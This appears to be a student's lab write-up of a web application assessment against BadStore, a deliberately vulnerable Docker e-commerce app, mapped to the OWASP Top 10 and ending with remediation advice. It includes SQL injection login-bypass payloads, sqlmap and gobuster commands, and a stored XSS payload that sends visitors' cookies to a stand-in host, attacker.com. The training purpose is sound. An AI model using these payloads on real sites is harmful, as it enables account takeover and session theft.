# Lab 02 — Web Application Security: BadStore v1.2

[![Tools](https://img.shields.io/badge/Tools-Burp_Suite_·_Gobuster_·_SQLmap-00FF41?style=flat-square)](.)
[![OWASP](https://img.shields.io/badge/Framework-OWASP_Top_10-000000?style=flat-square)](https://owasp.org/)
[![Vulns](https://img.shields.io/badge/Vulnerabilities_Found-5-red?style=flat-square)](.)
[![Result](https://img.shields.io/badge/Result-Auth_Bypass_+_XSS-success?style=flat-square)](.)

## Objective

Perform a web application security assessment against BadStore v1.2 — a deliberately vulnerable e-commerce application. Identify, exploit and document vulnerabilities mapped to the OWASP Top 10 framework, then provide remediation guidance.

## Environment

```
Attacker:  Kali Linux (Docker container)
Target:    BadStore v1.2 (Docker — cyberacademylabs/badstore)
Port:      80 (HTTP)
```

```bash
# Pull and start BadStore
docker pull cyberacademylabs/badstore
docker run -p 80:33 cyberacademylabs/badstore start
# Access via browser: http://172.18.0.x:80
```

## Methodology — OWASP Testing Guide v4

### Phase 1 — Reconnaissance & Directory Enumeration

```bash
# Discover hidden directories and endpoints
gobuster dir \
  -u http://172.18.0.x \
  -w /usr/share/wordlists/dirb/common.txt \
  -x php,html,txt

# Key findings
/cgi-bin/     (Status: 403)
/admin/       (Status: 200) ← Admin panel exposed
/cgi-bin/badstore.cgi  (Status: 200) ← Main application
```

**Finding:** Admin panel accessible without authentication check at path level — Broken Access Control (OWASP A01:2021).

### Phase 2 — SQL Injection Testing

Manual testing via Burp Suite Intruder with custom payload lists:

```
# Login form — test payloads
Username: ' OR '1'='1
Username: admin'--
Username: ' OR 1=1--
Password: anything
```

```bash
# Automated confirmation with SQLmap
sqlmap -u "http://172.18.0.x/cgi-bin/badstore.cgi?action=login" \
  --forms --dbs --level=3

# Result
[+] Parameter 'searchquery' is vulnerable to SQL Injection
[+] Backend DBMS: MySQL >= 5.0
[+] Authentication bypass successful
```

**Finding:** Login form vulnerable to SQL Injection — authentication bypassed with `' OR '1'='1` payload. Full database access achieved. (OWASP A03:2021)

### Phase 3 — Cross-Site Scripting (XSS)

```javascript
// Stored XSS payload injected in guestbook/comment fields
<script>alert('XSS by LTrujillo — Stored')</script>
<img src=x onerror="document.location='http://attacker.com/steal?c='+document.cookie">
```

**Finding:** Stored XSS confirmed in guestbook module — payload persists and executes for every visitor. Session hijacking possible. (OWASP A03:2021)

### Phase 4 — Security Headers Analysis

```bash
curl -I http://172.18.0.x
```

| Header | Present | Issue |
|--------|---------|-------|
| Content-Security-Policy | ❌ Missing | XSS amplification |
| X-Frame-Options | ❌ Missing | Clickjacking risk |
| X-Content-Type-Options | ❌ Missing | MIME sniffing |
| Strict-Transport-Security | ❌ Missing | Downgrade attack |

## Findings Summary — OWASP Top 10 Mapping

| # | Vulnerability | OWASP | Severity |
|---|--------------|-------|----------|
| 1 | SQL Injection — Login bypass | A03:2021 | 🔴 Critical |
| 2 | Stored XSS — Guestbook module | A03:2021 | 🔴 High |
| 3 | Broken Access Control — Admin panel | A01:2021 | 🔴 High |
| 4 | Security Misconfiguration — Headers | A05:2021 | 🟠 Medium |
| 5 | Weak Authentication — No account lockout | A07:2021 | 🟠 Medium |

## Remediation

1. **SQL Injection:** Replace raw SQL queries with parameterized queries / prepared statements. Use an ORM. Input validation and escaping.
2. **Stored XSS:** Sanitize and encode all user-supplied input before rendering. Implement Content Security Policy (CSP).
3. **Broken Access Control:** Enforce server-side authorization checks on every admin endpoint — never rely on client-side visibility.
4. **Security Headers:** Add CSP, X-Frame-Options, HSTS, X-Content-Type-Options to all responses.
5. **Authentication:** Implement account lockout after N failed attempts, MFA, and strong password policies.

## Key Takeaways

- Manual testing with Burp Suite Intruder is essential — automated scanners miss logic flaws
- SQL Injection and XSS remain the most prevalent web vulnerabilities (OWASP 2021)
- A single unvalidated input can cascade into full application compromise
- Security headers are a low-effort, high-impact defensive layer

## Tools Used

| Tool | Purpose |
|------|---------|
| Gobuster | Directory/file enumeration |
| Burp Suite | HTTP proxy, manual testing, Intruder |
| SQLmap | Automated SQL injection detection |
| Kali Linux | Attack platform |
| Docker | Isolated lab environment |

---

📄 [Full Lab Report (PDF)](./lab-report.pdf)  
🌐 [Portfolio](https://ltrujillo96.github.io) · ⚠️ *Educational purposes only — legal controlled environment*
